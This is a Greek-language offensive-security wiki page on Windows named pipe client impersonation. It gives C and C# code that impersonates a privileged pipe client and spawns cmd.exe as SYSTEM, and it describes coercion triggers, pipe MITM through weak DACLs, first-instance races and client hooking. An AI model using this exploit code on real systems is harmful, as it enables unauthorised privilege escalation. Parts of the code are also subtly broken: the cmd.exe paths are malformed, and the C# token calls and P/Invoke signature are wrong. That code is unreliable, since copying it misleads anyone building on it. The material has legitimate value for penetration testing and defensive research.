# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Παραποίηση ταυτότητας πελάτη επώνυμου σωλήνα

{{#include ../../banners/hacktricks-training.md}}

Η πλαστοπροσωπία πελάτη μέσω επώνυμου σωλήνα είναι ένα πρωτόγονο στοιχείο τοπικής κλιμάκωσης προνομίων, που επιτρέπει σε ένα νήμα διακομιστή επώνυμου σωλήνα να υιοθετήσει το περιβάλλον ασφαλείας ενός πελάτη που συνδέεται σε αυτόν. Στην πράξη, ένας εισβολέας που μπορεί να εκτελέσει κώδικα με SeImpersonatePrivilege μπορεί να εξαναγκάσει έναν προνομιούχο πελάτη (π.χ. μια υπηρεσία SYSTEM) να συνδεθεί σε έναν σωλήνα που ελέγχει ο εισβολέας, να καλέσει τη συνάρτηση ImpersonateNamedPipeClient, να αντιγράψει το διακριτικό που προκύπτει σε ένα πρωτεύον διακριτικό και να εκκινήσει μια διεργασία ως ο πελάτης (συχνά NT AUTHORITY\SYSTEM).<sup>[[2]](#references)</sup>

Αυτή η σελίδα εστιάζει στην βασική τεχνική. Για αλυσίδες εκμετάλλευσης από άκρο σε άκρο που εξαναγκάζουν το SYSTEM να συνδεθεί στον σωλήνα σας, δείτε τις σελίδες της οικογένειας Potato που αναφέρονται παρακάτω.

## <span class="translation-source-anchor" id="tldr"></span>Συνοπτικά
- Δημιουργήστε έναν επώνυμο σωλήνα: \\.\pipe\<random> και περιμένετε μια σύνδεση.
- Κάντε ένα προνομιούχο στοιχείο να συνδεθεί σε αυτόν (spooler/DCOM/EFSRPC/κ.λπ.).
- Διαβάστε τουλάχιστον ένα μήνυμα από τον σωλήνα και, στη συνέχεια, καλέστε τη συνάρτηση ImpersonateNamedPipeClient.
- Ανοίξτε το διακριτικό πλαστοπροσωπίας από το τρέχον νήμα, καλέστε DuplicateTokenEx(TokenPrimary) και CreateProcessWithTokenW/CreateProcessAsUser για να αποκτήσετε μια διεργασία SYSTEM.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>Απαιτήσεις και βασικά API
- Προνόμια που συνήθως απαιτούνται από τη διεργασία/νήμα που καλεί:
  - SeImpersonatePrivilege για την επιτυχή πλαστοπροσωπία ενός πελάτη που συνδέεται και για τη χρήση του CreateProcessWithTokenW.
  - Εναλλακτικά, αφού πλαστοπροσωπήσετε το SYSTEM, μπορείτε να χρησιμοποιήσετε το CreateProcessAsUser, το οποίο ενδέχεται να απαιτεί SeAssignPrimaryTokenPrivilege και SeIncreaseQuotaPrivilege (αυτά παρέχονται όταν πλαστοπροσωπείτε το SYSTEM).
- Βασικά API που χρησιμοποιούνται:<sup>[[1]](#references)[[4]](#references)</sup>
  - CreateNamedPipe / ConnectNamedPipe
  - ReadFile/WriteFile (πρέπει να διαβάσετε τουλάχιστον ένα μήνυμα πριν από την πλαστοπροσωπία)
  - ImpersonateNamedPipeClient και RevertToSelf
  - OpenThreadToken, DuplicateTokenEx(TokenPrimary)
  - CreateProcessWithTokenW ή CreateProcessAsUser
- Επίπεδο πλαστοπροσωπίας: για να εκτελεστούν χρήσιμες ενέργειες τοπικά, ο πελάτης πρέπει να επιτρέπει το SecurityImpersonation (προεπιλογή για πολλούς τοπικούς πελάτες RPC/επώνυμων σωλήνων). Οι πελάτες μπορούν να το περιορίσουν σε επίπεδο Identification με τα SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION κατά το άνοιγμα του σωλήνα.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>Ελάχιστη ροή εργασιών Win32 (C)
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- Αν η ImpersonateNamedPipeClient επιστρέψει ERROR_CANNOT_IMPERSONATE (1368), βεβαιωθείτε ότι διαβάσατε πρώτα από τον σωλήνα και ότι ο πελάτης δεν περιόρισε την πλαστοπροσωπία στο επίπεδο Identification.
- Προτιμήστε τη DuplicateTokenEx με SecurityImpersonation και TokenPrimary, για να δημιουργήσετε ένα πρωτεύον διακριτικό κατάλληλο για τη δημιουργία διεργασίας.

## <span class="translation-source-anchor" id="net-quick-example"></span>Γρήγορο παράδειγμα .NET
Στο .NET, το NamedPipeServerStream μπορεί να κάνει πλαστοπροσωπία μέσω του RunAsClient. Αφού ξεκινήσει η πλαστοπροσωπία, αντιγράψτε το διακριτικό του νήματος και δημιουργήστε μια διεργασία.
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>Συνήθεις ενεργοποιητές/τρόποι εξαναγκασμού για να συνδεθεί το SYSTEM στον αγωγό σας
Αυτές οι τεχνικές εξαναγκάζουν προνομιούχες υπηρεσίες να συνδεθούν στον επώνυμο αγωγό σας, ώστε να μπορείτε να τις πλαστοπροσωπήσετε:
- Ενεργοποίηση μέσω RPC του Print Spooler (PrintSpoofer)
- Παραλλαγές ενεργοποίησης DCOM/ανακλώμενου NTLM (RoguePotato/JuicyPotato[NG], GodPotato)
- Αγωγοί EFSRPC (EfsPotato/SharpEfsPotato)

Δείτε εδώ αναλυτικές οδηγίες χρήσης και πληροφορίες συμβατότητας:

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

Αν χρειάζεστε απλώς ένα πλήρες παράδειγμα δημιουργίας του αγωγού και πλαστοπροσωπίας για την εκκίνηση μιας διεργασίας SYSTEM μέσω ενεργοποίησης από υπηρεσία, δείτε:

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>Κατάχρηση IPC επώνυμων αγωγών και MITM (ACL, αγώνες πρώτης παρουσίας, παρεμβολή σε πελάτες)

Όταν μια προνομιούχα υπηρεσία και μια διεργασία χαμηλών προνομίων επικοινωνούν μέσω του `\\.\pipe\...`, αντιμετωπίστε τον αγωγό όπως κάθε άλλο μη έμπιστο όριο IPC. Πέρα από την κλασική πλαστοπροσωπία από την πλευρά του διακομιστή, οι αδύναμες ACL αγωγών, οι μη ασφαλείς σημαίες δημιουργίας και οι αποφάσεις εμπιστοσύνης από την πλευρά του πελάτη μπορούν επίσης να αποτελέσουν μέσα τοπικής κλιμάκωσης προνομίων.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>Πρώτα, απαριθμήστε τους υποψήφιους αγωγούς
- Καταγράψτε γρήγορα τους αγωγούς από το PowerShell: `Get-ChildItem \\.\pipe\`
- Το `pipelist64.exe` των Sysinternals είναι χρήσιμο για τον εντοπισμό του αριθμού παρουσιών και των αγωγών μίας παρουσίας.
- Δώστε προτεραιότητα στα ονόματα που χρησιμοποιούνται από υπηρεσίες που εκτελούνται ως `SYSTEM`, ιδιαίτερα από βοηθητικά προγράμματα, προγράμματα ενημέρωσης, προγράμματα εκκίνησης και μεσίτες διεπαφής χρήστη.

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>MITM μέσω επιτρεπτικών DACL και πρόσθετων παρουσιών αγωγού
- Κάθε διεργασία που μπορεί να επικοινωνήσει με έναν προνομιούχο διακομιστή μπορεί ήδη να δοκιμάσει τυχαίες εισόδους στο πρωτόκολλό του και να αναζητήσει προνομιούχες ενέργειες.<sup>[[7]](#references)</sup>
- Η πιο ενδιαφέρουσα περίπτωση είναι όταν η DACL παρέχει `FILE_GENERIC_WRITE`/`GENERIC_WRITE` στο αντικείμενο του αγωγού. Στους επώνυμους αγωγούς αυτό περιλαμβάνει έμμεσα το `FILE_CREATE_PIPE_INSTANCE` (το `FILE_APPEND_DATA` χρησιμοποιεί το ίδιο bit), επομένως ένας εισβολέας μπορεί να δημιουργήσει μια ακόμα παρουσία διακομιστή με το ίδιο όνομα.
- Επειδή οι παρουσίες αντιστοιχίζονται με σειρά FIFO, οι παρουσίες που δημιουργούνται από τον εισβολέα και οι νόμιμες παρουσίες μπορούν να εναλλάσσονται: δημιουργήστε μια κακόβουλη παρουσία με το `CreateNamedPipe`, έπειτα ανοίξτε τον επώνυμο αγωγό με το ίδιο όνομα χρησιμοποιώντας το `CreateFile` και περιμένετε να συνδεθεί ένας πραγματικός πελάτης στην κακόβουλη παρουσία διακομιστή.
- Αποτέλεσμα: παρατηρήστε, τροποποιήστε, αναμεταδώστε ή αποσυγχρονίστε προνομιούχο IPC, χωρίς να χρειάζεται να ελέγχετε την αρχική διεργασία διακομιστή.

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>Αγώνας πρώτης παρουσίας στους περιγραφείς ασφαλείας αγωγών
- Το `lpSecurityAttributes` ορίζει την DACL μόνο κατά τη δημιουργία της πρώτης παρουσίας ενός ονόματος αγωγού.<sup>[[4]](#references)[[7]](#references)</sup>
- Αν μια προνομιούχα υπηρεσία ξεκινήσει με καθυστέρηση και δεν χρησιμοποιεί το `FILE_FLAG_FIRST_PIPE_INSTANCE`, ένας εισβολέας μπορεί να δημιουργήσει εκ των προτέρων το όνομα του αγωγού με επιτρεπτική DACL και έπειτα να αφήσει την υπηρεσία να δημιουργήσει επόμενες παρουσίες στο πλαίσιο περιβάλλοντος ασφαλείας που έχει επιλέξει ο εισβολέας.
- Αυτό μετατρέπει την εκκίνηση της υπηρεσίας σε συνθήκη ανταγωνισμού: κέρδισε την πρώτη παρουσία και, στη συνέχεια, συνδέσου στους επόμενους πελάτες ή κάνε MITM χρησιμοποιώντας την αποδυναμωμένη ACL.
- Μέτρο μετριασμού για τους αμυνόμενους και βασικό σημείο ελέγχου για τους επιτιθέμενους: ελέγξτε αν το `CreateNamedPipe(..., dwOpenMode, ...)` περιλαμβάνει το `FILE_FLAG_FIRST_PIPE_INSTANCE`. Αν όχι, δοκιμάστε να δημιουργήσετε τον σωλήνα εκ των προτέρων, πριν ξεκινήσει η υπηρεσία.

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>Οι έλεγχοι PID/υπογραφής είναι ενίσχυση της ασφάλειας, όχι όριο ασφαλείας
- Ορισμένα προϊόντα προσπαθούν να περιορίσουν την πρόσβαση ελέγχοντας το `GetNamedPipeClientProcessId`, τη διαδρομή της εικόνας διεργασίας ή τον υπογράφοντα Authenticode του συνδεόμενου πελάτη.<sup>[[7]](#references)</sup>
- Αυτό βοηθά μόνο μέχρι να εισαγάγετε κώδικα στον νόμιμο πελάτη: μόλις βρεθείτε μέσα στην έμπιστη διεργασία, κληρονομείτε ακριβώς το πλαίσιο PID/εικόνας/υπογραφής που αναμένει ο διακομιστής.
- Σε εφαρμογές επιτραπέζιου υπολογιστή με διαχωρισμένη αρχιτεκτονική, είναι συχνά ευκολότερο να εγκαταστήσετε όργανα στη διεργασία UI/βοηθού χαμηλών προνομίων παρά να επιτεθείτε απευθείας στην υπηρεσία `SYSTEM`.

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>Προσαρμόστε τα hooks του πελάτη στο μοντέλο I/O του
- Σύγχρονο I/O: παρεμβληθείτε στο `NtWriteFile` πριν η κλήση συστήματος χρησιμοποιήσει το buffer και ελέγξτε/τροποποιήστε το `NtReadFile` μετά την επιστροφή του.<sup>[[7]](#references)</sup>
- Επικαλυπτόμενο I/O: αποθηκεύστε τα `OVERLAPPED`/`IoStatusBlock` που παρατηρούνται στο `NtReadFile` και, στη συνέχεια, ελέγξτε το buffer αφού ολοκληρωθεί το `GetOverlappedResult` ή η σχετική αναμονή.
- Θύρες ολοκλήρωσης: το `GetQueuedCompletionStatus` καταλήγει στο `NtRemoveIoCompletion`· το επιστρεφόμενο `ApcContext` συνδέεται με το `OVERLAPPED` που χρησιμοποιήθηκε από την αρχική ανάγνωση, το οποίο είναι το σωστό σημείο αναφοράς για να εντοπίσετε το buffer που έχει πλέον συμπληρωθεί.
- Ρουτίνες ολοκλήρωσης (`ReadFileEx`): η callback ολοκλήρωσης παραδίδεται ως APC. Αν θέλετε να αλλοιώσετε τα δεδομένα που επιστρέφονται ή να εισαγάγετε συνθετικές απαντήσεις, κάντε hook στην πραγματική ρουτίνα ολοκλήρωσης και, για προσαρμοσμένη εισαγωγή, χρησιμοποιήστε έναν διανομέα `QueueUserAPC` με ένα όρισμα, ο οποίος ανακατασκευάζει τα 3 αναμενόμενα ορίσματα της ρουτίνας.<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>Σημειώσεις για τα εργαλεία
- Το [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/) μεσολαβεί στην κίνηση named-pipe μέσω μιας εισαγόμενης βοηθητικής DLL και παρέχει ροή εργασίας τύπου Burp για επεξεργασία/επανάληψη.<sup>[[6]](#references)</sup>
- Το [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe) ακολουθεί προσέγγιση βασισμένη στο Frida και εστιάζει στο hooking των `NtReadFile`/`NtWriteFile` μαζί με τα ασύγχρονα σημεία αναφοράς/ολοκλήρωσης που αναφέρθηκαν παραπάνω και, στη συνέχεια, προωθεί την κίνηση σε ροή εργασίας επεξεργασίας μέσω WebSocket.<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>Λειτουργικές επισημάνσεις
- Οι named pipes έχουν χαμηλή καθυστέρηση· οι μεγάλες παύσεις κατά την επεξεργασία των buffer μπορεί να προκαλέσουν αδιέξοδο σε εύθραυστες υπηρεσίες.<sup>[[7]](#references)</sup>
- Οι πελάτες που βασίζονται σε overlapped I/O/θύρες ολοκλήρωσης/APC χρειάζονται διαφορετικά hooks από τις απλές παρεμβολές των `ReadFile`/`WriteFile`.
- Η εισαγωγή κώδικα στον έμπιστο πελάτη είναι θορυβώδης και γενικά είναι προτιμότερο να περιορίζεται στην ανάπτυξη exploits, στην αντίστροφη μηχανική πρωτοκόλλων ή σε fuzzing σε τοπικό εργαστήριο.

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>Αντιμετώπιση προβλημάτων και παγίδες
- Πρέπει να διαβάσετε τουλάχιστον ένα μήνυμα από τον σωλήνα πριν καλέσετε το ImpersonateNamedPipeClient· διαφορετικά θα λάβετε ERROR_CANNOT_IMPERSONATE (1368).<sup>[[1]](#references)</sup>
- Αν ο πελάτης συνδεθεί με SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION, ο διακομιστής δεν μπορεί να κάνει πλήρη impersonation· ελέγξτε το επίπεδο impersonation του διακριτικού μέσω GetTokenInformation(TokenImpersonationLevel).<sup>[[3]](#references)</sup>
- Το CreateProcessWithTokenW απαιτεί SeImpersonatePrivilege από την καλούσα διεργασία. Αν αποτύχει με ERROR_PRIVILEGE_NOT_HELD (1314), χρησιμοποιήστε το CreateProcessAsUser αφού πρώτα έχετε κάνει impersonation του SYSTEM.
- Βεβαιωθείτε ότι ο περιγραφέας ασφαλείας του σωλήνα σας επιτρέπει στην υπηρεσία-στόχο να συνδεθεί, αν τον ενισχύετε· από προεπιλογή, η πρόσβαση στους σωλήνες κάτω από το \\.\pipe καθορίζεται από την DACL του διακομιστή.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Τεκμηρίωση Windows: ImpersonateNamedPipeClient](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team: Κλιμάκωση προνομίων μέσω επώνυμων σωλήνων των Windows](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft: Ασφάλεια και δικαιώματα πρόσβασης σε επώνυμους σωλήνες](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft: Συνάρτηση CreateNamedPipe](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft: Διακομιστής επώνυμου σωλήνα με χρήση ρουτινών ολοκλήρωσης](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap – εργαλείο διακομιστή μεσολάβησης για επώνυμους σωλήνες των Windows](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv: Παρεμβολή σε επώνυμους σωλήνες των Windows](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv: thats_no_pipe](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
